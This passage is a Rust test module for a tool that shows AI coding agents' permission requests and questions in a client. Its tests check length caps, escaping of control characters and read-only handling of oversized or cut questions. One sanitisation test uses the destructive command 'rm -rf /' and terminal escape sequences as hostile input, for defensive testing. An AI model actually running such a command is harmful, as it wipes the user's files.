        let o = claude_permission("a", k(), None, &p);
        assert!(o.options.iter().any(|x| x.effect == Effect::AllowAlways));
    }
    #[test]
    fn collapsed_codex_detail_stays_within_the_cap() {
        let mut c = payload("codex/payload-PermissionRequest-Bash.json");
        c.tool_input["command"] = "a".repeat(DETAIL_CHARS - 5).into();
        for collapsed in [false, true] {
            let o = codex_permission("a", k(), None, &c, collapsed);
            assert!(o.detail.chars().count() <= DETAIL_CHARS, "{collapsed}");
        }
        // No reason line: the body alone fits, the collapsed note would not.
        c.tool_input = serde_json::json!({"command": "a".repeat(DETAIL_CHARS - 12)});
        let o = codex_permission("a", k(), None, &c, true);
        assert!(o.detail.chars().count() <= DETAIL_CHARS);
        c.tool_input = serde_json::json!({"command": "a".repeat(DETAIL_CHARS - 500)});
        let o = codex_permission("a", k(), None, &c, true);
        assert!(o.detail.ends_with("Enlarge the pane to answer here."));
    }
    #[test]
    fn backslashes_and_edge_whitespace_are_shown() {
        let d = |c: &str| detail_of(Some("Bash"), &serde_json::json!({"command": c}));
        assert_eq!(d("echo \\u{7}"), "$ echo \\\\u{7}");
        assert_ne!(d("echo \\u{7}"), d("echo \u{7}"));
        assert_eq!(d(" ls \u{3000}\n"), "$ \\u{20}ls\\u{20}\\u{3000}\\n");
    }
    #[test]
    fn too_many_questions_or_options_or_clashing_labels_are_invalid() {
        let q = |opts: Vec<Value>| serde_json::json!({"question":"Q","header":"H","options":opts});
        let o = |l: &str| serde_json::json!({"label": l});
        let five: Vec<Value> = (0..5).map(|_| q(vec![o("A")])).collect();
        assert!(question_specs(&serde_json::json!({"questions": five})).is_err());
        let four: Vec<Value> = (0..4).map(|_| q(vec![o("A")])).collect();
        assert!(question_specs(&serde_json::json!({"questions": four})).is_ok());
        let ten: Vec<Value> = (0..10).map(|i| o(&format!("L{i}"))).collect();
        assert!(question_specs(&serde_json::json!({"questions":[q(ten.clone())]})).is_err());
        assert!(question_specs(&serde_json::json!({"questions":[q(ten[..9].to_vec())]})).is_ok());
        let long = "x".repeat(300);
        let clash = vec![o(&format!("{long}1")), o(&format!("{long}2"))];
        assert!(question_specs(&serde_json::json!({"questions":[q(clash)]})).is_err());
        assert!(
            question_specs(&serde_json::json!({"questions":[q(vec![o("A"), o("A")])]})).is_err()
        );
        let mut p = payload("claude/payload-PreToolUse-AskUserQuestion.json");
        p.tool_input["questions"] =
            serde_json::json!([q((0..10).map(|i| o(&format!("L{i}"))).collect())]);
        let r = claude_question("a", k(), None, &p, true).unwrap();
        assert_eq!(r.answer_path, AnswerPath::None);
        assert!(r.options.is_empty());
    }
    #[test]
    fn hostile_text_is_cleaned_and_capped() {
        let mut p = payload("claude/payload-PermissionRequest-Bash.json");
        p.tool_name = Some("Ba\u{1b}[31msh\u{202e}".into());
        p.tool_input["command"] = format!("rm -rf /\u{7}{}", "x".repeat(5000)).into();
        let o = claude_permission("a", k(), None, &p);
        assert_eq!(o.title, "Ba[31msh");
        assert!(o.detail.chars().count() <= DETAIL_CHARS && !o.detail.contains('\u{7}'));
    }
    /// Hand-built while writing the `hook_mapping` size check (the fuzzer has
    /// not reached it on its own): one answerable question at its field caps,
    /// in 4-byte characters, encodes to about 77 KB (the first question is
    /// carried twice), and a client drops any agent over 64 KiB. The daemon
    /// publishes it read-only instead (registry `bounded`).
    #[test]
    fn a_single_question_at_every_cap_is_published_read_only() {
        let p = payload("../fuzz/hook_mapping-oversize-question.json");
        let obs = claude_question("a", k(), None, &p, true).unwrap();
        assert_eq!(obs.answer_path, AnswerPath::Keys, "the mapping alone offers it");
        let mut registry = acd_core::Registry::new("m".into());
        registry.apply(acd_core::Observation::AgentUpsert(acd_core::AgentObs {
            id: "a".into(),
            source: acd_protocol::Source::Herdr,
            kind: acd_protocol::AgentKind::Claude,
            title: "t".into(),
            cwd: None,
            project: None,
            state: acd_protocol::AgentState::Working,
            failed: false,
            last_message: None,
            can_send: true,
            role: acd_protocol::AgentRole::Main,
            parent_title: None,
            waiting_on: None,
            open: None,
        }));
        registry.apply(acd_core::Observation::RequestSeen(obs));
        let agent = registry.agents().remove(0);
        assert!(serde_json::to_vec(&agent).unwrap().len() <= acd_protocol::MAX_AGENT_BYTES);
        assert!(!agent.pending.unwrap().is_answerable());
    }
    /// Whole or read-only (as #83 for permission cards): question text,
    /// header, label or description that was cut or altered is never
    /// answerable by key. Fixture: a 5000-char question, one option.
    #[test]
    fn a_cut_question_is_read_only() {
        let p = payload("../fuzz/hook_mapping-cut-question.json");
        let o = claude_question("a", k(), None, &p, true).unwrap();
        assert!(o.detail.ends_with('…'), "the text is cut");
        assert_eq!(o.answer_path, AnswerPath::None);
        assert!(!o.free_text);
        for (field, v) in [
            ("header", serde_json::json!({"question":"Q","header":"H".repeat(300),"options":[{"label":"A"}]})),
            ("label", serde_json::json!({"question":"Q","header":"H","options":[{"label":"L".repeat(300)}]})),
            ("description", serde_json::json!({"question":"Q","header":"H","options":[{"label":"A","description":"d".repeat(500)}]})),
            ("control char", serde_json::json!({"question":"Q\u{7}","header":"H","options":[{"label":"A"}]})),
        ] {
            let mut p = p.clone();
            p.tool_input = serde_json::json!({ "questions": [v] });
            let o = claude_question("a", k(), None, &p, true).unwrap();
            assert_eq!(o.answer_path, AnswerPath::None, "{field}");
        }
        let mut ok = p.clone();
        ok.tool_input = serde_json::json!({"questions":[{"question":" Q ","header":"H","options":[{"label":"A","description":"d"}]}]});
        assert_eq!(claude_question("a", k(), None, &ok, true).unwrap().answer_path, AnswerPath::Keys);
    }
    // Hook payload logging is covered in tests/coverage_adapters.rs
    // (failed_dispatches_classify_conservatively_and_never_log_server_text).
}
